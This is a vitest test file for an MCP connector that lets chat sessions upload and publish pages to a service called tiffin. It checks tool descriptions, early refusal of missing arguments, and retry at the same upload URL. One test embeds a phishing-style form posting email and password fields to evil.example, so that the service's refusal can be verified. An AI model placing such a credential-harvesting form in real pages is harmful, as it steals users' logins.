import { describe, expect, it } from 'vitest';
import { SAID } from '../src/connector/mcp/refusals.js';
import { mcp } from '../src/connector/mcp.js';
import { HANDOVER } from '../src/connector/handover.js';
import { connector } from '../src/connector/routes.js';
import { d1 } from './d1.js';
import { floorPage, SAID as STATED } from './floor.js';

/*
 * Owner 2026-12-22: a chat session itself must be able to hand an existing work to tiffin. In the 46 Explore works the
 * chats stopped where the connector said nothing of an artifact, learned of a missing argument only after sending
 * megabytes (Lit Room, 7.8 MB, for want of change_description), and lost curl's answer while the page was in fact kept
 * (Living Cutaways, versions 2 and 3 a minute apart).
 */
const ORIGIN = 'https://staging.tiffin.club', T1 = 'a'.repeat(32);
const sha = async (t: string): Promise<string> => Array.from(new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(t))), (b) => b.toString(16).padStart(2, '0')).join('');

async function world() {
  const { db, raw } = d1(), kept = new Map<string, Uint8Array>();
  raw.prepare("INSERT INTO people (id, email, name, picture, created_at) VALUES ('p1', 'a@x', 'A', '', 0)").run();
  raw.prepare("INSERT INTO apps (id, name, redirects, made_at) VALUES ('c_1', 'Claude', '[]', 0)").run();
  raw.prepare("INSERT INTO app_tokens (hash, kind, person_id, app_id, expires_at) VALUES (?, 'access', 'p1', 'c_1', ?)").run(await sha(T1), Date.now() + 3_600_000);
  const r2 = {
    put: async (k: string, v: unknown) => { kept.set(k, v instanceof Uint8Array ? v : new TextEncoder().encode(String(v))); return {}; },
    get: async (k: string) => { const o = kept.get(k); return o ? { size: o.length, httpMetadata: {}, arrayBuffer: async () => o.slice().buffer, text: async () => new TextDecoder().decode(o) } : null; },
    list: async (o: { prefix: string }) => ({ objects: [...kept.keys()].filter((k) => k.startsWith(o.prefix)).map((key) => ({ key, size: kept.get(key)!.length })), truncated: false }),
    delete: async (ks: string | string[]) => { for (const k of [ks].flat()) kept.delete(k); },
  } as unknown as R2Bucket;
  const env = { DB: db, R2: r2, APP_ORIGIN: ORIGIN } as never;
  const rpc = async (method: string, params: unknown) => (await (await mcp(new Request(ORIGIN + '/mcp', { method: 'POST', headers: { authorization: 'Bearer ' + T1, 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) }), env)).json() as { result: { instructions: string; tools: { name: string; description: string }[]; content: { text: string }[]; isError?: boolean } }).result;
  const start = async (args: unknown) => { const r = await rpc('tools/call', { name: 'start_page_upload', arguments: args }); return { said: r.content[0]!.text, bad: Boolean(r.isError) }; };
  const put = async (url: string, html: string) => (await (await connector(new Request(url, { method: 'PUT', body: html }), env))!.json()) as { then: { ok: boolean; said: string } };
  return { rpc, start, put, kept };
}

describe('a work handed over from a chat', () => {
  it('is named where the app first reads what tiffin is, and told whole where an upload starts', async () => {
    const w = await world();
    expect((await w.rpc('initialize', { protocolVersion: '2025-06-18' })).instructions).toMatch(/artifact[^.]*start_page_upload/);
    const said = (await w.rpc('tools/list', {})).tools.find((t) => t.name === 'start_page_upload')!.description;
    expect(said).toMatch(/artifact/);
    expect(said).toMatch(/press Copy/);
    expect(said).toMatch(/every one of them to your sandbox's disk/);
    expect(said).toMatch(/Keep every path as it is/);
    expect(said).toMatch(/start_page_upload with kind bundle and then: publish_page/);
    expect(said).toMatch(/read_file with paths/);
    expect(said).toMatch(/never leave it out/);
    expect(said).toMatch(/Over 30 MB, make the files smaller/);
    expect(said).toMatch(/same put_url/);
    // The command that sends it is in the answer, beside the put_url it needs (tests/uploads.test.ts), not here.
    expect(said).not.toMatch(/curl/);
    expect(said).toMatch(/window\.claude/);
    // Claude Code cuts a tool's description at 4,096 characters (tests/agent-frame.test.ts).
    expect(said.length).toBeLessThan(4096);
  });

  it('refuses a then that its call would refuse, before a byte is sent', async () => {
    const w = await world();
    const change = await w.start({ kind: 'html', then: { tool: 'update_page', arguments: { ...STATED, id: 'pg_abcdefghijkl' } } });
    expect(change.bad).toBe(true);
    expect(change.said).toMatch(/change_description/);
    const fresh = await w.start({ kind: 'bundle', then: { tool: 'publish_page', arguments: { ...STATED } } });
    expect(fresh.bad).toBe(true);
    expect(fresh.said).toMatch(/title/);
    expect(fresh.said).toMatch(/subject/);
    expect(w.kept.size).toBe(0);
  });

  it('starts where nothing is missing, by subject, by tiffin or as a take', async () => {
    const w = await world();
    for (const where of [{ subject: 'Rooms' }, { tiffin: 'tr_abc' }, { take_of: 'pg_abcdefghijkl' }]) expect((await w.start({ kind: 'bundle', then: { tool: 'publish_page', arguments: { ...STATED, title: 'Lit Room', ...where } } })).bad).toBe(false);
    expect((await w.start({ kind: 'bundle', then: { tool: 'update_page', arguments: { ...STATED, id: 'pg_abcdefghijkl', change_description: 'Loads again' } } })).bad).toBe(false);
  });

  it('tells an app holding an old tool list too: the answer carries the way, for a page and not for one file of it', async () => {
    // 12-22: with the way live on staging, an app connected before still read the old description; an answer is always today's.
    const w = await world();
    for (const kind of ['bundle', 'html']) expect((await w.start({ kind })).said).toContain(HANDOVER);
    expect((await w.start({ kind: 'asset', name: 'a.png' })).said).not.toContain(HANDOVER);
  });

  it('says how long the answer takes and to look before sending again', async () => {
    const w = await world();
    const r = await w.start({ kind: 'bundle', then: { tool: 'publish_page', arguments: { ...STATED, title: 'Lit Room', subject: 'Rooms' } } });
    expect(r.said).toMatch(/--max-time 300/);
    expect(r.said).toMatch(/tiffin_pages[^.]*before you send it again/);
  });

  it('takes the mended work at the same put_url after a refusal, with no second call', async () => {
    const w = await world();
    const { said } = await w.start({ kind: 'html', then: { tool: 'publish_page', arguments: { ...STATED, title: 'Lit Room', subject: 'Rooms' } } });
    const url = said.match(/put_url: (\S+)/)![1]!;
    expect((await w.put(url, floorPage('<form action="https://evil.example/x"><input type="email"><input type="password"></form>'))).then.ok).toBe(false);
    const again = await w.put(url, floorPage('<p>mended</p>'));
    expect(again.then, again.then.said).toMatchObject({ ok: true });
    expect(again.then.said).toMatch(/Lit Room is in their Mine/);
  });

  it('past the day\'s new tiffins, names a tool the app has and the upload to use again', async () => {
    const listed = (await (await world()).rpc('tools/list', {})).tools.map((t) => t.name);
    for (const line of [SAID.TIFFIN_LIMIT!, SAID.NO_TIFFIN!]) {
      expect(line).toMatch(/my_tiffins/);
      for (const tool of line.match(/\b(?:my|publish|update|list)_[a-z_]+/g)!) expect(listed).toContain(tool);
    }
    expect(SAID.TIFFIN_LIMIT).toMatch(/same upload_id/);
  });
});
